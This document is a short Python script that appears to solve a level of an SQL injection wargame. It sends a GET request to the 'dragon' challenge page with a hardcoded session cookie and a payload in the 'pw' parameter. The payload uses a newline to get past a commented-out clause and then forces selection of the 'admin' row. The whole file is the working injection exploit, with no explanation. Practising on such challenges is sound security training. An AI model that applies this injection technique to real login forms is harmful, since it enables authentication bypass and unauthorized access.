import requests

url = "https://los.rubiya.kr/chall/dragon_51996aa769df79afbf79eb4d66dbcef6.php"

payload ='\n and 0 or id="admin" #'

res = requests.get(url, params={
    'pw': payload
}, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

print(res.text)